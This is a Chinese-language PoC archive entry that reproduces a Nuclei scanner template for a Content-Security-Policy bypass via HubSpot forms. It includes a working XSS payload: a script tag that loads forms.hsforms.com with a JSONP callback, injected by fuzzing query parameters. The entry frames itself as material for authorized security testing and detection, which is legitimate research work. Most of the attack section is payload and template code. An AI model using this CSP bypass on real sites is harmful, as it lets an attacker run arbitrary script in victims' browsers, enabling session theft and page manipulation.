---
title: 'hsforms-csp-bypass: Content-Security-Policy Bypass - HSForms'
cve: ''
severity: 中危
type: ''
vendor: ''
product: hsforms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hsforms-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/6PKGMmtdFtY8CxsieaCvfAhkTX_Pl5WUG_J3yRmJNiIDm-NlqZK99920JmJ0qoOXzGPwphoNQ1NXmM0Lc85dHdlJ4hKDyY6MNHjdN0dCyg
references:
- https://s4e.io/tools/hsforms-content-security-policy-bypass-scanner
- https://community.hubspot.com/t5/APIs-Integrations/Content-Security-Policy-and-Embedded-Hubspot-Forms/m-p/320730
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://labs.detectify.com/ethical-hacking/content-security-policy-csp-bypassing-form-action-with-reflected-xss/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# hsforms-csp-bypass: Content-Security-Policy Bypass - HSForms

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6PKGMmtdFtY8CxsieaCvfAhkTX_Pl5WUG_J3yRmJNiIDm-NlqZK99920JmJ0qoOXzGPwphoNQ1NXmM0Lc85dHdlJ4hKDyY6MNHjdN0dCyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：hsforms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: hsforms-csp-bypass

info:
  name: Content-Security-Policy Bypass - HSForms
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,hsforms,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "hsforms.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: hsforms_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://forms.hsforms.com/embed/v3/form/1/00000000-0000-0000-0000-000000000000?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "hsforms_csp_xss == true"
# digest: 4b0a00483046022100a9c3e2816c6dcfc34d479497e6d9e4e23f84c3fce2f367d800ef60b60ec1f173022100f21d919d6a3aec09402bc77c91bf8025308ca6a4a28034a755320cf4fc79cfd3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hsforms-csp-bypass-content-security-policy-bypass-hsforms.yaml`](../../pocs/2025/2025_hsforms-csp-bypass-content-security-policy-bypass-hsforms.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hsforms-csp-bypass.yaml
- https://s4e.io/tools/hsforms-content-security-policy-bypass-scanner
- https://community.hubspot.com/t5/APIs-Integrations/Content-Security-Policy-and-Embedded-Hubspot-Forms/m-p/320730
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://labs.detectify.com/ethical-hacking/content-security-policy-csp-bypassing-form-action-with-reflected-xss/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
